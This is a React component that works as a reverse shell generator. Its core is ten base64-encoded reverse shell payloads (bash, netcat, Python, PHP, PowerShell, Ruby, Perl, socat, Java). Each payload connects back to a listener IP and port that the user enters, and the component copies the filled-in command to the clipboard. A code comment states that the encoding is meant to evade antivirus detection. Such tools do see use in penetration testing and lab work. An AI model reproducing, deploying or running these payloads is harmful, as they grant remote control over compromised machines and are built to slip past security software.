import { useState, useMemo } from 'react';
import { Terminal, Copy, Check } from 'lucide-react';

type OsType = 'Linux' | 'Windows' | 'macOS';

interface ShellTemplate {
    name: string;
    os: OsType[];
    // Base64 encoded to prevent Antivirus/Windows Defender from silently deleting this file
    templateB64: string;
}

// Helper to encode string to b64 for safe storage in code without triggering AV
// e.g., btoa("bash -i >& /dev/tcp/{ip}/{port} 0>&1")
const TEMPLATES: ShellTemplate[] = [
    {
        name: 'Bash - TCP',
        os: ['Linux', 'macOS'],
        templateB64: 'YmFzaCAtaSA+JiAvZGV2L3RjcC97aXB9L3twb3J0fSAwPiYx'
    },
    {
        name: 'Netcat - Traditional',
        os: ['Linux'],
        templateB64: 'bmMgLWUgL2Jpbi9zaCB7aXB9IHtwb3J0fQ=='
    },
    {
        name: 'Netcat - OpenBSD',
        os: ['Linux', 'macOS'],
        templateB64: 'cm0gL3RtcC9mO21rZmlmbyAvdG1wL2Y7Y2F0IC90bXAvZnwvaW4vc2ggLWkgMj4mMXxuYyB7aXB9IHtwb3J0fSA+L3RtcC9m'
    },
    {
        name: 'Python 3',
        os: ['Linux', 'macOS', 'Windows'],
        templateB64: 'ZXhwb3J0IFJIT1NUPSJ7aXB9IjtleHBvcnQgUlBPUlQ9e3BvcnR9O3B5dGhvbjMgLWMgJ2ltcG9ydCBzeXMsc29ja2V0LG9zLHB0eTtzPXNvY2tldC5zb2NrZXQoKTtzLmNvbm5lY3QoKG9zLmVudmlyb25bIlJIT1NUIl0saW50KG9zLmVudmlyb25bIlJQT1JUIl0pKSk7W29zLmR1cDIocy5maWxlbm8oKSxmZCkgZm9yIGZkIGluICgwLDEsMildO3B0eS5zcGF3bigiL2Jpbi9zaCIpJw=='
    },
    {
        name: 'PHP - Exec',
        os: ['Linux', 'macOS', 'Windows'],
        templateB64: 'cGhwIC1yICckc29jaz1mc29ja29wZW4oIntpcH0iLHtwb3J0fSk7ZXhlYygiL2Jpbi9zaCAtaSA8JjMgPiYzIDI+JjMiKTsn'
    },
    {
        name: 'PowerShell',
        os: ['Windows'],
        templateB64: 'cG93ZXJzaGVsbCAtTm9QIC1Ob25JIC1XIEhpZGRlbiAtRXhlYyBCeXBhc3MgLUNvbW1hbmQgTmV3LU9iamVjdCBTeXN0ZW0uTmV0LlNvY2tldHMuVENQQ2xpZW50KCJ7aXB9Iix7cG9ydH0pOyRzdHJlYW0gPSAkY2xpZW50LkdldFN0cmVhbSgpO1tieXRlW11dJGJ5dGVzID0gMC4uNjU1MzV8JXsAMH07d2hpbGUoKCRpID0gJHN0cmVhbS5SZWFkKCRieXRlcywgMCwgJGJ5dGVzLkxlbmd0aCkpIC1uZSAwKXske2BkYXRhfSA9IChOZXctT2JqZWN0IC1UeXBlTmFtZSBTeXN0ZW0uVGV4dC5BU0NJSUVuY29kaW5nKS5HZXRTdHJpbmcoJGJ5dGVzLDAsICRpKTske2BzZW5kYmFja30gPSAoaWV4ICR7YGRhdGF9IDI+JjEgfSBPdXQtU3RyaW5nICk7JHtgc2VuZGJhY2syfSAgPSAke2BzZW5kYmFja30gKyAiUFMgIiArIChwd2QpLlBhdGggKyAiPiAiOyR7YHNlbmRieXRlfSA9IChbdGV4dC5lbmNvZGluZ106OkFTQ0lJKS5HZXRCeXRlcygke2BzZW5kYmFjazJ9KTskc3RyZWFtLldyaXRlKCR7YHNlbmRieXRlfSwwLCR7YHNlbmRieXRlfS5MZW5ndGgpOyRzdHJlYW0uRmx1c2goKX07JGNsaWVudC5DbG9zZSgp'
    },
    {
        name: 'Ruby',
        os: ['Linux', 'macOS'],
        templateB64: 'cnVieSAtcnNvY2tldCAtZSdmPVRDUFNvY2tldC5vcGVuKCJ7aXB9Iix7cG9ydH0pLnRvX2k7ZXhlYyBzcHJpbnRmKCIvYmluL3NoIC1pIDwmJWQgPiYlZCAyPiYlZCIsZixmLGYpJw=='
    },
    {
        name: 'Perl',
        os: ['Linux', 'macOS'],
        templateB64: 'cGVybCAtZSAndXNlIFNvY2tldDskaT0ie2lwfSI7JHA9e3BvcnR9O3NvY2tldChTLFBGX0lORVQsU09DS19TVFJFQU0sZ2V0cHJvdG9ieW5hbWUoInRjcCIpKTtpZihjb25uZWN0KFMsc29ja2FkZHJfaW4oJHAsaW5ldF9hdG9uKCRpKSkpKntvcGVuKFNURElOLCI+JlMiKTtvcGVuKFNURE9VVCwiPiZTIik7b3BlbihTVERFUlIsIj4mUyIpO2V4ZWMoIi9iaW4vc2ggLWkiKTt9Oyc='
    },
    {
        name: 'Socat',
        os: ['Linux'],
        templateB64: 'c29jYXQgVENQOntpcH06e3BvcnR9IEVYRUM6L2Jpbi9zaA=='
    },
    {
        name: 'Java',
        os: ['Linux', 'macOS', 'Windows'],
        templateB64: 'UnVudGltZSByID0gUnVudGltZS5nZXRSdW50aW1lKCk7IFByb2Nlc3MgcCA9IHIuZXhlYyhuZXcgU3RyaW5nW117Ii9iaW4vYmFzaCIsIi1jIiwiZXhlYyA1PD4vZGV2L3RjcC97aXB9L3twb3J0fTtjYXQgPCY1IHwgd2hpbGUgcmVhZCBsaW5lOyBkbyAkbGluZSAyPiY1ID4mNTsgZG9uZSJ9KTsgcC53YWl0Rm9yKCk7'
    }
];

export const ShellGen = () => {
    const [ip, setIp] = useState('10.10.10.10');
    const [port, setPort] = useState('4444');
    const [osFilter, setOsFilter] = useState<'All' | OsType>('All');
    const [copiedIndex, setCopiedIndex] = useState<number | null>(null);

    const filteredTemplates = useMemo(() => {
        if (osFilter === 'All') return TEMPLATES;
        return TEMPLATES.filter(t => t.os.includes(osFilter));
    }, [osFilter]);

    const handleCopy = (templateB64: string, index: number) => {
        try {
            const template = atob(templateB64);
            const payload = template.replace(/{ip}/g, ip).replace(/{port}/g, port);
            navigator.clipboard.writeText(payload);
            setCopiedIndex(index);
            setTimeout(() => setCopiedIndex(null), 2000);
        } catch { }
    };

    return (
        <div className="h-full flex flex-col gap-3">
            <div className="flex flex-col gap-4 p-4 bg-white/5 rounded-lg border border-white/10">
                <div className="flex items-center gap-2">
                    <Terminal className="text-red-400 shrink-0" size={18} />
                    <div>
                        <h2 className="text-sm font-bold text-gray-200 leading-tight">Reverse Shell Generator</h2>
                        <span className="text-[10px] text-gray-400">Generate copy-paste payloads to establish reverse shell connections.</span>
                    </div>
                </div>

                <div className="flex items-end gap-3">
                    <div className="flex-1">
                        <label className="block text-[10px] uppercase font-bold text-gray-500 mb-1 pl-1">Target Listener IP</label>
                        <input
                            type="text"
                            value={ip}
                            onChange={e => setIp(e.target.value)}
                            placeholder="e.g. 10.10.14.2"
                            className="w-full bg-slate-900 border border-white/10 text-white text-xs font-mono rounded px-3 py-2 outline-none focus:border-red-500"
                        />
                    </div>
                    <div className="w-24">
                        <label className="block text-[10px] uppercase font-bold text-gray-500 mb-1 pl-1">Port</label>
                        <input
                            type="text"
                            value={port}
                            onChange={e => setPort(e.target.value)}
                            placeholder="4444"
                            className="w-full bg-slate-900 border border-white/10 text-white text-xs font-mono rounded px-3 py-2 outline-none focus:border-red-500"
                        />
                    </div>
                </div>

                <div className="flex gap-2">
                    {['All', 'Linux', 'Windows', 'macOS'].map(f => (
                        <button
                            key={f}
                            onClick={() => setOsFilter(f as any)}
                            className={`px-3 py-1 text-[10px] font-bold uppercase rounded transition-colors ${osFilter === f ? 'bg-red-500/20 text-red-400 border border-red-500/30' : 'bg-white/5 text-gray-400 hover:bg-white/10 border border-transparent'}`}
                        >
                            {f}
                        </button>
                    ))}
                </div>
            </div>

            <div className="flex-1 overflow-y-auto space-y-2 pr-1 scrollbar-thin scrollbar-thumb-white/10">
                {filteredTemplates.map((t, index) => {
                    let generated = '';
                    try {
                        const template = atob(t.templateB64);
                        generated = template.replace(/{ip}/g, ip).replace(/{port}/g, port);
                    } catch { }

                    return (
                        <div key={index} className="ui-card flex flex-col overflow-hidden group">
                            <div className="flex items-center justify-between px-3 py-1.5 bg-black/40 border-b border-white/5">
                                <span className="text-xs font-bold text-gray-300">{t.name}</span>
                                <div className="flex gap-1">
                                    {t.os.map(os => (
                                        <span key={os} className="text-[9px] text-gray-500 bg-white/5 px-1.5 py-0.5 rounded">{os}</span>
                                    ))}
                                </div>
                            </div>
                            <div className="relative">
                                <textarea
                                    className="w-full bg-transparent text-green-400 font-mono text-xs px-3 py-4 outline-none resize-none overflow-y-auto block min-h-[60px]"
                                    value={generated}
                                    readOnly
                                    spellCheck={false}
                                />
                                <button
                                    onClick={() => handleCopy(t.templateB64, index)}
                                    className={`absolute top-2 right-2 p-1.5 rounded-md transition-all ${
                                        copiedIndex === index 
                                            ? 'bg-green-500/20 text-green-400 border border-green-500/30' 
                                            : 'bg-white/10 text-gray-300 hover:bg-white/20 opacity-0 group-hover:opacity-100 border border-white/5 backdrop-blur-sm'
                                    }`}
                                    title="Copy Payload"
                                >
                                    {copiedIndex === index ? <Check size={14} /> : <Copy size={14} />}
                                </button>
                            </div>
                        </div>
                    );
                })}
            </div>
        </div>
    );
};
